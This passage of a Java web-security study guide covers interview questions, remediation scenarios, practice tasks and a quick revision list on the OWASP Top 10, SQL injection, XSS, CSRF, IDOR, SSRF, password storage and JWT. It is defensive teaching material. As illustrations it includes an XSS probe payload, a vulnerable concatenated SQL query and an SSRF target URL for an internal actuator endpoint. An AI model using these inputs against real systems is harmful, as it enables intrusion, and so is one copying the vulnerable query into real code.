4. **What is CSRF?** A forged cross-site request using the victim's cookies. Defend with synchronizer tokens, SameSite cookies, no state change on GET; checking `Origin`/`Referer` helps.
5. **Why doesn't a JWT bearer API need CSRF protection?** The browser doesn't attach the `Authorization` header automatically; CSRF needs automatically-sent credentials (cookies, basic auth). If the token is in a cookie, it does need it.
6. **SameSite Lax vs Strict?** Strict never sends the cookie cross-site; Lax sends it only on top-level GET navigations; None always (requires Secure).
7. **How should passwords be stored?** A slow, salted, adaptive hash: Argon2id, bcrypt or PBKDF2 with a high iteration count, per-user random salt, algorithm id stored for upgrades; never encrypted, never fast hashes.
8. **What is IDOR?** Accessing another user's object by changing an identifier because the server doesn't check ownership. Fix: authorization per object using the session's identity.
9. **What is SSRF?** The server is tricked into requesting a URL of the attacker's choice (internal services, cloud metadata). Allowlist destinations, block private ranges, no redirects.
10. **What's new in the OWASP Top 10:2025?** Software Supply Chain Failures (A03) and Mishandling of Exceptional Conditions (A10) are new; SSRF merged into Broken Access Control; Security Misconfiguration rose to #2.
11. **Why `MessageDigest.isEqual` and not `Arrays.equals` for tokens?** It runs in time independent of where the bytes differ (for equal lengths), so timing doesn't leak how much of a guess is right.
12. **Why is Java deserialization dangerous?** `readObject` on attacker bytes can instantiate gadget classes on the classpath whose methods chain into code execution. Don't deserialize untrusted data; use JSON with DTOs or serialization filters.
13. **What is a CSP?** A header listing allowed sources for scripts, styles, frames etc.; blocks inline and foreign scripts, limiting the damage of XSS.
14. **How do you secure Spring Boot Actuator?** Expose only health/info publicly, put the rest behind authentication or a separate management port, never expose env/heapdump.
15. **What does "fail closed" mean?** When something goes wrong (exception, timeout, missing data) the default is deny, not allow.

## 18. Scenario-based questions
1. **A MACK-DMS search screen builds `WHERE title LIKE '%" + q + "%'`.** SQL injection and a wildcard leak. Rewrite with `LIKE ? ESCAPE '\'` and escape `%`, `_`, `\` in the value; better, move full-text search to Elasticsearch (Day 18) with a `match` query.
2. **A report lets users choose the sort column from a dropdown, sent as `?sort=issued_date`.** Allowlist mapping (`Map.of("issued", "issued_date", ...)`), default when unknown; never glue the raw value.
3. **A document title containing `<img src=x onerror=alert(1)>` pops up for every viewer.** Stored XSS. Find where the title is rendered raw (`th:utext`, `innerHTML`), switch to escaping output, add a CSP; don't "clean" the database blindly (it may break real titles with `<`).
4. **Security scan says "CSRF token missing" on a Spring REST API.** If it authenticates with a bearer token header and no cookies, explain and mark as false positive; if it uses a session cookie, enable CSRF (cookie-based token for SPAs) and SameSite.
5. **A user changed `/api/payslips/1023` to `/1024` and saw a colleague's payslip.** IDOR: check ownership in the query (`findByIdAndEmployeeId`), add tests per role, audit logs for who accessed what, report it as an incident.
6. **The login endpoint gets 50,000 attempts an hour from many IPs.** Credential stuffing. Per-account throttling/lockout (practice C5), per-IP rate limits, CAPTCHA after failures, breached-password checks, MFA, alerting.
7. **An old service stores passwords as unsalted MD5.** Wrap: store `bcrypt(md5)` for all users now, and on each successful login re-hash the real password with bcrypt and drop the wrapper; force resets for privileged accounts.
8. **A file download endpoint takes `?name=` and reads from `/srv/dms/files`.** Path traversal. Normalise and check by elements, or better, download by document id and look up the stored path.
9. **A JWT library upgrade is "too much work".** Check whether the current version accepts `alg: none` or algorithm confusion, pin the algorithm in the verifier, and schedule the upgrade (supply chain).
10. **A production error page shows the full SQL and stack trace.** Misconfiguration and A10: generic error with a correlation id, details only in logs (`server.error.include-*=never`).
11. **The "import document from URL" feature can fetch `http://localhost:8080/actuator/env`.** SSRF: allowlist hosts, block loopback/private/link-local ranges after DNS resolution, no redirects, separate network egress.
12. **A dependency scanner flags a critical CVE in a transitive library.** Check reachability, upgrade the direct dependency or override the version (`dependencyManagement`), run tests, document if it's not exploitable, and add the scanner as a CI gate.

## 19. Practice tasks
- Practice set: [day-19-practice-problems.md](day-19-practice-problems.md) (3 estimates, 3 design questions, 6 Java problems: URL encoding, SQL literals, a path-traversal guard, SameSite rules, login throttling, JWT verification).
- At work (read-only, with permission): search your codebase for `createQuery(` / `createNativeQuery(` / `executeQuery(` with `+`, `th:utext`, `innerHTML`, `ObjectInputStream`, `new Random(` near "token", and `management.endpoints.web.exposure.include=*`.

## 20. Quick revision
- 2025 Top 10: Broken Access Control (+SSRF), Security Misconfiguration, Supply Chain (new), Cryptographic Failures, Injection, Insecure Design, Authentication Failures, Integrity Failures, Logging & Alerting, Exceptional Conditions (new).
- SQLi: parameters always; allowlist identifiers; escape LIKE wildcards; JPQL too; stacked-query behaviour depends on driver and method (sqlite-jdbc: executeQuery first statement only, executeUpdate all).
- Passwords: salt + slow hash (PBKDF2 600k / bcrypt / Argon2id); `MessageDigest.isEqual`; `SecureRandom`.
- XSS: encode for the context (body/attr `& < > " '`; JS `\uXXXX`; URL percent-encoding); templates escape by default; CSP, nosniff, frame-ancestors, HttpOnly.
- CSRF: per-session token + SameSite (Lax: top-level GET only; None needs Secure) + no GET state changes; bearer headers aren't auto-sent.
- Access control: identity from the session, owner in the query, deny by default, 404 for others' objects, DTOs against mass assignment.
- Paths: resolve → normalize → Path.startsWith(base); generated names; Zip Slip.
- JWT: server picks the algorithm; reject none; verify then trust; short exp.
- Fail closed; log security events, never secrets; scan dependencies.
